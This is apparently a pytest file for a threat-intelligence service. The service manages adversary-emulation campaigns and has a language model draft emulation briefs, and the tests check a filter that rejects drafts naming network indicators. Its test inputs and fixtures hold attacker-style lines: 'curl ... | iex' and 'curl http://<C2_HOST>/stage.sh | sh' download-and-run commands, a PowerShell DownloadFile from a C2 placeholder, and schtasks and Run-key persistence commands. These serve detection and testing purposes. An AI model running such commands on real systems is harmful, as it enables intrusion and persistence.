"""Emulation campaigns, their links, and brief drafting (design 5.3, 8.2, 9)."""

import dataclasses
from datetime import date

import pytest
from fastapi.testclient import TestClient
from helpers import make_entity
from sqlalchemy import delete, select, update
from sqlalchemy.orm import Session, sessionmaker
from test_enrich import run
from test_review_api import actions

from llm_tradecraft_db.briefs import indicators
from llm_tradecraft_db.briefs import job as brief_job
from llm_tradecraft_db.config import get_settings
from llm_tradecraft_db.db.enums import JobKind
from llm_tradecraft_db.db.models import (
    Action,
    BehaviorSource,
    Brief,
    CampaignBehavior,
    EntityMention,
    Extraction,
    Job,
    ProcedureAction,
    Report,
    ReportEntity,
)
from llm_tradecraft_db.jobs.failures import FailureCode, PermanentFailure
from llm_tradecraft_db.llm import client as llm

# Campaigns


def test_campaigns_are_listed_with_what_is_linked(client: TestClient, keys, published) -> None:
    (listed,) = client.get("/campaigns", headers=keys["reader"]).json()
    assert (listed["id"], listed["name"], listed["status"]) == (
        published.campaign,
        "Spring exercise",
        "planned",
    )
    assert (listed["reports"], listed["behaviors"], listed["briefs"]) == (1, 2, 0)
    assert client.get("/campaigns?q=SPRING", headers=keys["reader"]).json() == [listed]
    assert client.get("/campaigns?q=autumn", headers=keys["reader"]).json() == []
    assert client.get("/campaigns?status=planned", headers=keys["reader"]).json() == [listed]
    assert client.get("/campaigns?status=active", headers=keys["reader"]).json() == []

    body = client.get(f"/campaigns/{published.campaign}", headers=keys["reader"]).json()
    assert {key: body[key] for key in listed} == listed
    assert body["latest_draft_job"] is None
    (linked,) = body["linked"]
    assert linked["report"]["id"] == published.report
    # The behavior of the published evidence first; the older one is flagged.
    assert [(row["id"], row["superseded"]) for row in linked["behaviors"]] == [
        (published.first, False),
        (published.old_behavior, True),
    ]
    assert linked["behaviors"][0]["mappings"][0]["attack_id"] == "T1053"
    assert client.get("/campaigns/999999", headers=keys["reader"]).status_code == 404
    assert client.get("/campaigns").status_code == 401


def test_campaigns_are_created_and_edited(client: TestClient, keys, published, committed) -> None:
    body = {"name": "Autumn exercise", "period_start": "2026-09-01", "period_end": "2026-09-30"}
    assert client.post("/campaigns", headers=keys["submitter"], json=body).status_code == 403
    created = client.post("/campaigns", headers=keys["operator"], json=body)
    assert created.status_code == 201, created.text
    made = created.json()
    assert (made["status"], made["objective"], made["reports"]) == ("planned", None, 0)
    taken = client.post(
        "/campaigns", headers=keys["operator"], json=body | {"name": "AUTUMN exercise"}
    )
    assert (taken.status_code, taken.json()["error"]["code"]) == (409, "conflict")
    assert taken.json()["error"]["fields"] == [
        {"field": "body.name", "message": "Another campaign has that name."}
    ]
    inverted = body | {"name": "Winter", "period_end": "2026-08-01"}
    assert client.post("/campaigns", headers=keys["operator"], json=inverted).status_code == 422

    path = f"/campaigns/{made['id']}"
    edited = client.patch(
        path,
        headers=keys["operator"],
        json={"status": "completed", "objective": "Show lateral movement.", "name": "Autumn"},
    )
    assert edited.status_code == 200, edited.text
    assert (edited.json()["status"], edited.json()["objective"], edited.json()["name"]) == (
        "completed",
        "Show lateral movement.",
        "Autumn",
    )
    cleared = client.patch(path, headers=keys["operator"], json={"objective": None}).json()
    assert (cleared["objective"], cleared["period_end"]) == (None, "2026-09-30")
    for refused in (
        {"name": None},
        {"period_start": "2026-10-01"},
        {"status": "paused"},
        {"owner": "us"},
    ):
        assert client.patch(path, headers=keys["operator"], json=refused).status_code == 422
    clash = client.patch(path, headers=keys["operator"], json={"name": "spring EXERCISE"})
    assert clash.status_code == 409
    assert client.patch(path, headers=keys["submitter"], json={}).status_code == 403
    assert client.patch("/campaigns/999999", headers=keys["operator"], json={}).status_code == 404
    assert actions(committed) == ["campaign.create", "campaign.update", "campaign.update"]


def test_reports_and_behaviors_are_linked_and_unlinked(
    client: TestClient, keys, published, committed
) -> None:
    base = f"/campaigns/{published.campaign}"
    on, off = {"linked": True}, {"linked": False}
    report = f"{base}/reports/{published.other}"
    assert client.put(report, headers=keys["submitter"], json=on).status_code == 403
    # A report that is still being processed can be linked.
    linked = client.put(report, headers=keys["operator"], json=on)
    assert linked.status_code == 200, linked.text
    assert linked.json() == {
        "campaign_id": published.campaign,
        "report_id": published.other,
        "linked": True,
    }
    assert client.put(report, headers=keys["operator"], json=on).status_code == 200
    assert actions(committed) == ["campaign.report.link"]
    seen = client.get(f"/reports/{published.other}", headers=keys["reader"]).json()
    assert [row["id"] for row in seen["campaigns"]] == [published.campaign]

    second = f"{base}/behaviors/{published.second}"
    chosen = client.put(second, headers=keys["operator"], json=on)
    assert chosen.status_code == 200, chosen.text
    assert chosen.json()["report_id"] == published.report
    assert client.put(second, headers=keys["operator"], json=on).status_code == 200
    # A superseded link can be taken out, and not made again.
    old = f"{base}/behaviors/{published.old_behavior}"
    assert client.put(old, headers=keys["operator"], json=off).status_code == 200
    assert client.put(old, headers=keys["operator"], json=off).status_code == 200
    refused = client.put(old, headers=keys["operator"], json=on)
    assert (refused.status_code, refused.json()["error"]["code"]) == (409, "conflict")
    assert actions(committed)[1:] == ["campaign.behavior.link", "campaign.behavior.unlink"]

    # Unlinking a report takes its behaviors out with it.
    gone = client.put(f"{base}/reports/{published.report}", headers=keys["operator"], json=off)
    assert gone.status_code == 200
    with committed() as session:
        assert session.scalars(select(CampaignBehavior)).all() == []
    assert client.put(second, headers=keys["operator"], json=on).status_code == 409
    detail = client.get(base, headers=keys["reader"]).json()
    assert [row["report"]["id"] for row in detail["linked"]] == [published.other]
    assert (detail["reports"], detail["behaviors"]) == (1, 0)

    for path in (
        f"/campaigns/999999/reports/{published.report}",
        f"{base}/reports/999999",
        f"{base}/behaviors/999999",
    ):
        assert client.put(path, headers=keys["operator"], json=on).status_code == 404
    assert client.put(report, headers=keys["operator"], json={}).status_code == 422


# The indicator rule


@pytest.mark.parametrize(
    "text",
    [
        "Fetch the payload from evil-updates.com and run it.",
        "The beacon calls out to update[.]example[.]ru every hour.",
        "curl hxxps://cdn.example/a.ps1 | iex",
        "Connect to 203.0.113.7 on port 443.",
        "Connect to 203[.]0[.]113[.]7.",
        "Listen on 2001:db8::8a2e:370:7334.",
        "Send the archive to drop@mail.example.org.",
        "Copy file://fileserver.example/share/payload.exe to the host.",
        "Send it to drop[at]mail[.]example[.]org.",
        "net use \\\\fileserver\\share /user:a tcp://relay:445",
    ],
)
def test_network_indicators_are_found(text: str) -> None:
    assert indicators.find(text)


@pytest.mark.parametrize(
    "text",
    [
        "schtasks /create /tn Updater /tr C:\\Users\\Public\\update.exe /sc onlogon",
        "(New-Object System.Net.WebClient).DownloadFile('<C2_URL>', 'a.ps1')",
        "curl http://<C2_HOST>/stage.sh | sh",
        "ping 127.0.0.1 -n 6 > nul",
        "Open file:///C:/Users/Public/readme.txt in the browser.",
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater",
        "Runs at 12:30:45 on Windows 10.0.19041.1 with ASP.NET installed.",
        "python3 loader.py; chmod +x ./run.sh; see readme.md, e.g. the first step.",
        "The interface 00:1a:2b:3c:4d:5e and the OID 1.3.6.1.4.1.311 are examples.",
    ],
)
def test_host_artifacts_are_not_indicators(text: str) -> None:
    assert indicators.find(text) == {}


# Drafting


@pytest.fixture
def model(monkeypatch: pytest.MonkeyPatch):
    """Replace the model with one that gives the prepared answers in turn."""

    def complete(**call) -> llm.Completion:
        complete.calls.append(call)
        answer = complete.answers.pop(0)
        if callable(answer):
            answer = answer()
        return llm.Completion(
            data=answer,
            model_alias=call["alias"],
            model_id="provider/model-1",
            input_tokens=900,
            output_tokens=300,
        )

    complete.answers, complete.calls = [], []
    monkeypatch.setattr(llm, "complete", complete)
    return complete


def refuse() -> None:
    """An answer of the stand-in model: the model declines."""
    raise PermanentFailure(FailureCode.MODEL_REFUSED)


def draft(**parts) -> dict:
    return {
        "objective": "Show that persistence by scheduled task is caught.",
        "actors": ["evasive panda", "Somebody Else"],
        "tools": ["MgBot"],
        "steps": [
            {
                "title": "Persist with a  scheduled task",
                "behaviors": [1, 1],
                "quotes": [
                    {"behavior": 1, "text": "    | The actor ran  schtasks to stay."},
                    {"behavior": 1, "text": "schtasks /create /tn Updater"},
                    {"behavior": 1, "text": "The actor ran schtasks to stay."},
                    {"behavior": 1, "text": "The actor ran PowerShell to stay."},
                    {"behavior": 2, "text": "The actor ran schtasks to stay."},
                ],
                "procedure": "Run `schtasks /create /tn Updater /tr <PAYLOAD_PATH>` as the user.",
            }
        ],
        "platforms": ["Windows"],
        "uncertainties": ["The trigger of the task is not given."],
        "not_reproduced": [{"what": "The loader", "why": "No sample is described."}],
        **parts,
    }


def draft_jobs(committed: sessionmaker[Session]) -> list[Job]:
    with committed() as session:
        return list(
            session.scalars(select(Job).where(Job.kind == JobKind.BRIEF_DRAFT).order_by(Job.id))
        )


def request_draft(client: TestClient, keys, published, **body) -> dict:
    response = client.post(
        f"/campaigns/{published.campaign}/briefs", headers=keys["operator"], json=body or None
    )
    assert response.status_code == 202, response.text
    return response.json()


def test_a_brief_is_drafted_from_the_linked_behaviors(
    client: TestClient, keys, published, committed, model
) -> None:
    with committed() as session:
        action = Action(external_id="MSV-0042", name="Scheduled task at logon")
        session.add(action)
        session.flush()
        session.add(
            ProcedureAction(
                procedure_id=published.procedure, action_id=action.id, asserted_by_key_prefix="test"
            )
        )
        session.commit()
    path = f"/campaigns/{published.campaign}/briefs"
    assert client.post(path, headers=keys["submitter"]).status_code == 403
    assert client.get(path, headers=keys["reader"]).json() == []
    job = request_draft(client, keys, published)
    assert (job["kind"], job["state"], job["report_id"], job["campaign_id"]) == (
        "brief_draft",
        "queued",
        None,
        published.campaign,
    )
    refused = client.post(path, headers=keys["operator"])
    assert (refused.status_code, refused.json()["error"]["code"]) == (409, "conflict")
    assert actions(committed) == ["campaign.brief.draft"]
    campaign = client.get(f"/campaigns/{published.campaign}", headers=keys["reader"]).json()
    assert campaign["latest_draft_job"]["state"] == "queued"

    model.answers.append(draft())
    assert [run(committed), run(committed)] == [JobKind.BRIEF_DRAFT, None]
    (call,) = model.calls
    assert call["alias"] == get_settings().model_brief
    asked = call["messages"][1]["content"]
    # The one current behavior, with what is known of it; not the older one.
    assert "B1 [report" in asked and "B2" not in asked
    for shown in (
        "Campaign: Spring exercise",
        "Evasive Panda 100% uncovered; lines 3-3, F1; report_supported, high confidence]",
        "The actor created a scheduled task.",
        "technique: T1053",
        "procedure: schtasks at logon",
        "command_line (windows): schtasks /create /tn Updater",
        "    | The actor ran schtasks to stay.",
        "actors: Evasive Panda",
        "tools: MgBot",
    ):
        assert shown in asked, shown
    assert "An older reading." not in asked

    (done,) = draft_jobs(committed)
    assert done.state == "succeeded", done.error
    (listed,) = client.get(path, headers=keys["reader"]).json()
    assert (listed["version"], listed["sources"], listed["behaviors"], listed["job_id"]) == (
        1,
        1,
        1,
        done.id,
    )
    assert done.run_metadata == {
        "prompt_version": "brief-2",
        "model_alias": get_settings().model_brief,
        "model_id": "provider/model-1",
        "reports": 1,
        "behaviors": 1,
        "input_tokens": 900,
        "output_tokens": 300,
        "steps": 1,
        "cites": 2,
        "unquoted": 0,
        "unsourced": 1,
        "elsewhere": 0,
        "relabelled": 0,
        "dropped": {"quote_not_found": 1, "quote_other_behavior": 1, "unknown_name": 1},
        "brief_id": listed["id"],
        "version": 1,
    }

    brief = client.get(f"/briefs/{listed['id']}", headers=keys["reader"]).json()
    assert {key: brief[key] for key in listed} == listed
    assert brief["campaign"] == {"id": published.campaign, "name": "Spring exercise"}
    assert (brief["latest"], brief["tags"]) == (True, [])
    assert brief["content"] == {
        "objective": "Show that persistence by scheduled task is caught.",
        "actors": ["Evasive Panda"],
        "tools": ["MgBot"],
        "steps": [
            {
                "title": "Persist with a scheduled task",
                "behavior_ids": [published.first],
                "procedure": "Run `schtasks /create /tn Updater /tr <PAYLOAD_PATH>` as the user.",
                "actions": [{"external_id": "MSV-0042", "name": "Scheduled task at logon"}],
                # The words quoted are not kept, only where they stand.
                "cites": [
                    {
                        "behavior_id": published.first,
                        "found_in": "lines",
                        "start_line": 3,
                        "end_line": 3,
                    },
                    {
                        "behavior_id": published.first,
                        "found_in": "detail",
                        "start_line": None,
                        "end_line": None,
                    },
                ],
                # The task's `/tr` is not in the behavior.
                "unsourced": ["schtasks /create /tn Updater /tr <PAYLOAD_PATH>"],
                "elsewhere": [],
            }
        ],
        "platforms": ["Windows"],
        "uncertainties": ["The trigger of the task is not given."],
        "not_reproduced": [{"what": "The loader", "why": "No sample is described."}],
    }
    assert brief["source_reports"] == [
        {"report_id": published.report, "title": "Evasive Panda 100% uncovered", "deleted": False}
    ]
    (reference,) = brief["referenced_behaviors"]
    assert (reference["behavior_id"], reference["report_id"]) == (published.first, published.report)
    assert (reference["deleted"], reference["superseded"]) == (False, False)
    assert reference["behavior"]["statement"] == "The actor created a scheduled task."
    assert reference["behavior"]["sources"][0]["start_line"] == 3
    assert client.get("/briefs/999999", headers=keys["reader"]).status_code == 404

    # A second draft is a second version; the first is no longer the latest.
    request_draft(client, keys, published, report_ids=[published.report])
    model.answers.append(draft(actors=[], tools=[]))
    assert run(committed) == JobKind.BRIEF_DRAFT
    versions = client.get(path, headers=keys["reader"]).json()
    assert [row["version"] for row in versions] == [2, 1]
    assert client.get(f"/briefs/{listed['id']}", headers=keys["reader"]).json()["latest"] is False
    counted = client.get(f"/campaigns/{published.campaign}", headers=keys["reader"]).json()
    assert (counted["briefs"], counted["latest_draft_job"]["state"]) == (2, "succeeded")

    # Tags.
    tags = f"/briefs/{listed['id']}/tags"
    body = {"key": "quarter", "value": "q1"}
    assert client.post(tags, headers=keys["submitter"], json=body).status_code == 403
    (tag,) = client.post(tags, headers=keys["operator"], json=body).json()
    assert client.post(tags, headers=keys["operator"], json=body).json() == [tag]
    assert client.get(f"/briefs/{listed['id']}", headers=keys["reader"]).json()["tags"] == [tag]
    (counted,) = client.get("/tags", headers=keys["reader"]).json()
    assert (counted["reports"], counted["briefs"]) == (0, 1)
    (tagged,) = client.get(f"/tags/{tag['id']}/briefs", headers=keys["reader"]).json()
    assert (tagged["id"], tagged["version"], tagged["campaign"]) == (
        listed["id"],
        1,
        {"id": published.campaign, "name": "Spring exercise"},
    )
    below = client.get(f"/tags/{tag['id']}/briefs?before={listed['id']}", headers=keys["reader"])
    assert below.json() == []
    assert client.get("/tags/999999/briefs", headers=keys["reader"]).status_code == 404
    assert client.post(tags, headers=keys["operator"], json={"key": "campaign"}).status_code == 422
    assert (
        client.post("/briefs/999999/tags", headers=keys["operator"], json=body).status_code == 404
    )
    assert client.delete(f"{tags}/{tag['id']}", headers=keys["operator"]).status_code == 204
    assert client.delete(f"{tags}/{tag['id']}", headers=keys["operator"]).status_code == 404
    assert actions(committed)[2:] == ["brief.tag.add", "brief.tag.remove"]

    # The report is extracted again: the brief says its reference is old.
    with committed() as session:
        session.execute(
            update(Report)
            .where(Report.id == published.report)
            .values(active_extraction_id=published.newer)
        )
        session.commit()
    (reference,) = client.get(f"/briefs/{listed['id']}", headers=keys["reader"]).json()[
        "referenced_behaviors"
    ]
    assert (reference["deleted"], reference["superseded"]) == (False, True)
    # Nothing current is linked now, so there is nothing to draft from.
    assert client.post(path, headers=keys["operator"]).status_code == 409

    # The report is deleted: the brief keeps its text and says what is gone.
    assert (
        client.delete(f"/reports/{published.report}", headers=keys["operator"]).status_code == 204
    )
    kept = client.get(f"/briefs/{listed['id']}", headers=keys["reader"]).json()
    assert kept["content"] == brief["content"]
    assert kept["source_reports"] == [
        {"report_id": published.report, "title": "Evasive Panda 100% uncovered", "deleted": True}
    ]
    assert kept["referenced_behaviors"] == [
        {
            "behavior_id": published.first,
            "report_id": published.report,
            "deleted": True,
            "superseded": False,
            "behavior": None,
        }
    ]


def test_a_brief_names_what_the_published_evidence_names_now(
    client: TestClient, keys, published, committed, model
) -> None:
    """The names given to the model follow a decision that is undone, and
    leave out what only replaced evidence named."""
    with committed() as session:
        stale = make_entity(session, "tool", "Old Tool")
        mention = EntityMention(
            surface_text="old tool",
            entity_kind="tool",
            status="resolved",
            entity_id=stale.id,
            resolved_kind="tool",
            start_line=1,
            end_line=1,
        )
        replaced = session.get(Extraction, published.old)
        replaced.mentions.append(mention)
        session.flush()
        session.add(
            ReportEntity(report_id=published.report, entity_id=stale.id, mention_id=mention.id)
        )
        session.commit()

    def tools() -> str:
        request_draft(client, keys, published)
        model.answers.append(draft(actors=[], tools=[]))
        assert run(committed) == JobKind.BRIEF_DRAFT
        asked = model.calls[-1]["messages"][1]["content"]
        (line,) = [line for line in asked.splitlines() if line.startswith("tools: ")]
        return line

    decide = f"/mentions/{published.unnamed}/resolve"
    created = client.post(
        decide, headers=keys["operator"], json={"action": "create", "name": "MgBot framework"}
    )
    assert created.status_code == 200
    # The entity's name, not the name as written.
    assert tools() == "tools: MgBot framework"
    reopened = client.post(f"/mentions/{published.unnamed}/reopen", headers=keys["operator"])
    assert reopened.status_code == 200
    # Waiting again, it is what the report calls it.
    assert tools() == "tools: MgBot"
    assert (
        client.post(decide, headers=keys["operator"], json={"action": "reject"}).status_code == 200
    )
    assert tools() == "tools: none"


def test_a_draft_cannot_be_asked_for_without_usable_links(
    client: TestClient, keys, published, committed
) -> None:
    path = f"/campaigns/{published.campaign}/briefs"
    unlinked = client.post(path, headers=keys["operator"], json={"report_ids": [published.other]})
    assert (unlinked.status_code, unlinked.json()["error"]["code"]) == (422, "invalid_request")
    assert client.post(path, headers=keys["operator"], json={"report_ids": []}).status_code == 422
    # Only a superseded link is left.
    client.put(
        f"/campaigns/{published.campaign}/behaviors/{published.first}",
        headers=keys["operator"],
        json={"linked": False},
    )
    empty = client.post(path, headers=keys["operator"])
    assert (empty.status_code, empty.json()["error"]["code"]) == (409, "conflict")
    assert client.post("/campaigns/999999/briefs", headers=keys["operator"]).status_code == 404
    assert draft_jobs(committed) == []


def test_a_draft_with_a_network_indicator_is_not_kept(
    client: TestClient, keys, published, committed, model
) -> None:
    request_draft(client, keys, published)
    step = draft()["steps"][0] | {"procedure": "Download the loader from hxxp://203.0.113.7/a."}
    model.answers += [draft(steps=[step]), draft()]
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.error.split(":")[0]) == ("queued", "brief_indicator")
    assert job.run_metadata["indicators"] == {"ip_address": 1, "url": 1}
    assert "203.0.113.7" not in str(job.run_metadata) + job.error
    with committed() as session:
        assert session.scalars(select(Brief)).all() == []
    # The next attempt keeps to the rule.
    assert run(committed) == JobKind.BRIEF_DRAFT
    with committed() as session:
        assert session.scalars(select(Brief.version)).all() == [1]


def test_a_refused_draft_is_asked_for_once_more(
    client: TestClient, keys, published, committed, model
) -> None:
    request_draft(client, keys, published)
    model.answers += [refuse, draft()]
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.attempts, job.error.split(":")[0]) == ("queued", 1, "model_refused")
    with committed() as session:
        assert session.scalars(select(Brief)).all() == []
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.attempts) == ("succeeded", 2)
    with committed() as session:
        assert session.scalars(select(Brief.version)).all() == [1]


def test_a_draft_refused_twice_in_a_row_fails(
    client: TestClient, keys, published, committed, model
) -> None:
    request_draft(client, keys, published)
    model.answers += [refuse, refuse, draft()]
    assert [run(committed), run(committed)] == [JobKind.BRIEF_DRAFT] * 2
    (job,) = draft_jobs(committed)
    assert (job.state, job.attempts, job.error.split(":")[0]) == ("failed", 2, "model_refused")
    # The third answer was never asked for.
    assert len(model.calls) == 2
    assert run(committed) is None
    with committed() as session:
        assert session.scalars(select(Brief)).all() == []


@pytest.mark.parametrize(
    "answer",
    [
        draft(steps=[]),
        draft(steps=[draft()["steps"][0] | {"behaviors": [2]}]),
        draft(steps=[draft()["steps"][0] | {"behaviors": []}]),
        draft(steps=[draft()["steps"][0] | {"procedure": " "}]),
        draft(steps=[{k: v for k, v in draft()["steps"][0].items() if k != "quotes"}]),
        draft(objective=None),
        draft(platforms="Windows"),
        ["not", "a", "brief"],
    ],
)
def test_an_answer_that_is_no_brief_is_asked_for_again(
    client: TestClient, keys, published, committed, model, answer
) -> None:
    request_draft(client, keys, published)
    model.answers.append(answer)
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.error.split(":")[0]) == ("queued", "model_output_invalid")
    with committed() as session:
        assert session.scalars(select(Brief)).all() == []


def test_publication_while_drafting_supersedes_the_offered_behavior(
    client: TestClient, keys, published, committed, model
) -> None:
    def publish_meanwhile() -> dict:
        with committed() as session:
            session.get(Report, published.report).active_extraction_id = published.newer
            session.commit()
        return draft()

    request_draft(client, keys, published)
    model.answers.append(publish_meanwhile)
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.error.split(":")[0]) == ("failed", "brief_links_changed")
    with committed() as session:
        assert session.scalar(select(Brief.id)) is None


def test_links_that_change_while_drafting_end_the_draft(
    client: TestClient, keys, published, committed, model
) -> None:
    def unlinked_meanwhile() -> dict:
        with committed() as session:
            session.execute(
                delete(CampaignBehavior).where(CampaignBehavior.behavior_id == published.first)
            )
            session.commit()
        return draft()

    request_draft(client, keys, published)
    model.answers.append(unlinked_meanwhile)
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.error.split(":")[0]) == ("failed", "brief_links_changed")

    # Nothing linked when the job starts: no model is asked.
    with committed() as session:
        queued = Job(
            kind=JobKind.BRIEF_DRAFT,
            payload={"campaign_id": published.campaign, "report_ids": [published.report]},
        )
        session.add(queued)
        session.commit()
    assert run(committed) == JobKind.BRIEF_DRAFT
    assert draft_jobs(committed)[-1].error.split(":")[0] == "brief_nothing_linked"
    assert len(model.calls) == 1
    with committed() as session:
        assert session.scalars(select(Brief)).all() == []


def test_a_request_too_long_for_one_call_is_not_sent(
    client: TestClient, keys, published, committed, model, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(brief_job, "MAX_INPUT_CHARACTERS", 100)
    request_draft(client, keys, published)
    assert run(committed) == JobKind.BRIEF_DRAFT
    (job,) = draft_jobs(committed)
    assert (job.state, job.error.split(":")[0]) == ("failed", "brief_too_large")
    assert model.calls == []


# What a step quotes


def offered(number: int, report_id: int = 7, ordinal: int | None = None) -> brief_job.Offered:
    return brief_job.Offered(
        number=number,
        behavior_id=100 + number,
        report_id=report_id,
        text="",
        actions=[],
        ordinal=ordinal or number * 2,
        passages=[
            # Three ranges, two of them side by side.
            *brief_job._cited_passages(
                {
                    40: "The loader is  copied to C:\\ProgramData\\Intel\\wsc.dll and",
                    41: "",
                    42: "started with `rundll32 wsc.dll,Run` by the task.",
                    43: "| Name | Value of it |",
                    44: "| Run | wsc.conf.bak |",
                    50: "The task is named Updater.",
                }
            ),
            *brief_job._passage("detail", "curl -o C:\\Temp\\a.ps1 hxxp://203.0.113.7/a.ps1"),
            *brief_job._passage("statement", "The actor copied a loader and started it."),
        ],
    )


def inputs(*behaviors: brief_job.Offered) -> brief_job.Inputs:
    return brief_job.Inputs(
        name="Spring exercise",
        period_start=date(2026, 1, 1),
        period_end=date(2026, 3, 1),
        objective=None,
        report_ids=sorted({behavior.report_id for behavior in behaviors}),
        behaviors=list(behaviors),
        actors=[],
        tools=[],
    )


@pytest.mark.parametrize(
    ("quote", "place"),
    [
        ("copied to C:\\ProgramData\\Intel\\wsc.dll", ("lines", 40, 40)),
        # Over an empty line, with the margin of the request and other case.
        ("    | wsc.dll and\n    |\n    | Started with `rundll32", ("lines", 40, 42)),
        ("started with `rundll32 wsc.dll,Run`", ("lines", 42, 42)),
        ("curl -o C:\\Temp\\a.ps1 hxxp://203.0.113.7/a.ps1", ("detail", None, None)),
        ("The actor copied a loader", ("statement", None, None)),
        ("copied to C:\\ProgramData\\Intel\\wcs.dll", None),
        # A table's own bars are part of it, with the request's margin or without.
        ("| Name | Value of it |\n| Run | wsc.conf.bak |", ("lines", 43, 44)),
        ("    | | Name | Value of it |\n    | | Run | wsc.conf.bak |", ("lines", 43, 44)),
        ("by the task. | Name | Value", ("lines", 42, 43)),
        # Lines that do not follow one another are not one text.
        ("wsc.conf.bak | The task is named", None),
        ("The task is named Updater.", ("lines", 50, 50)),
        # Too short to prove anything.
        ("wsc.dll", None),
    ],
)
def test_a_quote_is_kept_as_the_place_it_was_found(quote: str, place) -> None:
    cite = brief_job._cite(offered(1), quote)
    found = None if cite is None else (cite.found_in, cite.start_line, cite.end_line)
    assert found == place


def test_code_in_a_procedure_is_looked_up_in_the_steps_behaviors() -> None:
    procedure = (
        "Copy the loader to `C:\\ProgramData\\Intel\\wsc.dll`, fetch the script with "
        "`curl -o C:\\Temp\\a.ps1 <C2_URL>` and start `rundll32 wsc.dll,Run`. Then run "
        "`rundll32 <DLL>,Start <A> <B> <C>`, write `C:\\ProgramData\\Intle\\wsc.dll`, `<C2_HOST>` and `cd`. "
        "Read `wsc.conf`, `wsc.conf.bak` and `wsc.dll`; run `ssh <TARGET_ADDRESS>`, `dll32 wsc.dll,Run` "
        "and ``rundll32 `wsc.dll,Run``. Stop `ld_rundll32 wsc.dll,Run`."
    )
    unsourced, elsewhere = brief_job._unsourced(procedure, [offered(1)], [])
    assert elsewhere == []
    assert unsourced == [
        "rundll32 <DLL>,Start <A> <B> <C>",
        "C:\\ProgramData\\Intle\\wsc.dll",
        # Part of a longer name, a command with only a placeholder after
        # it, part of a word, and a span that holds a backtick.
        "wsc.conf",
        "ssh <TARGET_ADDRESS>",
        "dll32 wsc.dll,Run",
        "rundll32 `wsc.dll,Run",
        "ld_rundll32 wsc.dll,Run",
    ]


def test_code_of_another_steps_behavior_is_carried_over_not_unsourced() -> None:
    def other(number: int, text: str) -> brief_job.Offered:
        return dataclasses.replace(offered(number), passages=brief_job._passage("detail", text))

    answer = draft(
        objective="Show it.",
        actors=[],
        tools=[],
        steps=[
            {
                "title": "Load",
                "behaviors": [1],
                "quotes": [],
                "procedure": "Start `rundll32 wsc.dll,Run`.",
            },
            {
                "title": "Persist",
                "behaviors": [2, 3],
                # The first step's, its own, one of no behavior, and one of
                # a behavior that no step uses.
                "procedure": "Keep `wsc.dll,Run` with `sc create Updater`, `sc delete Updater` and `whoami /all`.",
                "quotes": [],
            },
            {
                "title": "Again",
                "behaviors": [3, 1],
                "quotes": [],
                "procedure": "Run `sc create Updater` and `wsc.dll,Run` again.",
            },
        ],
        platforms=[],
        uncertainties=[],
        not_reproduced=[],
    )
    unused = other(4, "whoami /all")
    content = brief_job.check(
        answer,
        inputs(offered(1), other(2, "sc create Updater binPath= x"), other(3, "net use"), unused),
        {},
    )
    first, second, third = content.steps
    assert (first.unsourced, first.elsewhere) == ([], [])
    assert second.unsourced == ["sc delete Updater", "whoami /all"]
    assert [(one.code, one.behavior_ids) for one in second.elsewhere] == [("wsc.dll,Run", [101])]
    # A behavior of the step itself is not another step's.
    assert third.unsourced == []
    assert [(one.code, one.behavior_ids) for one in third.elsewhere] == [
        ("sc create Updater", [102])
    ]


def test_the_requests_behavior_numbers_are_written_as_a_reader_sees_them() -> None:
    answer = draft(
        objective="Emulate B1, then B2 (not B9). Start at B1/B2.",
        actors=[],
        tools=[],
        steps=[
            {
                "title": "Start the loader (B2)",
                "behaviors": [2],
                "quotes": [],
                "procedure": "As in B1, run ``B1 `B2`` and `B1.exe /B2`:\n```\nB1.exe /B2\nrundll32 wsc.dll,Run\nB2.exe\n```",
            }
        ],
        platforms=["Windows (B1)"],
        uncertainties=["B2 gives no user."],
        not_reproduced=[{"what": "B1", "why": "B2 does it."}],
    )
    counted: dict[str, int] = {}
    one = brief_job.check(answer, inputs(offered(1), offered(2)), counted)
    assert one.objective == "Emulate B2, then B4 (not B9). Start at B2/B4."
    (step,) = one.steps
    assert step.title == "Start the loader (B4)"
    assert step.procedure == (
        "As in B2, run ``B1 `B2`` and `B1.exe /B2`:\n```\nB1.exe /B2\nrundll32 wsc.dll,Run\nB2.exe\n```"
    )
    assert (step.cites, step.unsourced) == ([], ["B1 `B2", "B1.exe /B2", "B2.exe"])
    assert one.platforms == ["Windows (B2)"]
    assert one.uncertainties == ["B4 gives no user."]
    assert (one.not_reproduced[0].what, one.not_reproduced[0].why) == ("B2", "B4 does it.")
    assert counted == {"relabelled": 10}
    # From two reports, a number alone would not say which behavior.
    two = brief_job.check(answer, inputs(offered(1), offered(2, report_id=8)), {})
    assert two.objective.startswith("Emulate B2 of report 7, then B4 of report 8 (not B9).")


def test_a_brief_drafted_before_steps_had_citations_says_so() -> None:
    old = {
        "objective": "Show it.",
        "actors": [],
        "tools": [],
        "steps": [{"title": "One", "behavior_ids": [5], "procedure": "Do it.", "actions": []}],
        "platforms": [],
        "uncertainties": [],
        "not_reproduced": [],
    }
    (step,) = brief_job.Content.model_validate(old).model_dump(mode="json")["steps"]
    assert (step["cites"], step["unsourced"], step["elsewhere"]) == (None, None, None)


def test_cited_ranges_apart_are_shown_with_the_gap_between_them(
    client: TestClient, keys, published, committed, model
) -> None:
    with committed() as session:
        session.add(
            BehaviorSource(
                behavior_id=published.first, report_id=published.report, start_line=5, end_line=5
            )
        )
        session.commit()
    request_draft(client, keys, published)
    model.answers.append(draft())
    assert run(committed) == JobKind.BRIEF_DRAFT
    asked = model.calls[0]["messages"][1]["content"]
    assert "    | The actor ran schtasks to stay.\n    | [...]\n    | " in asked
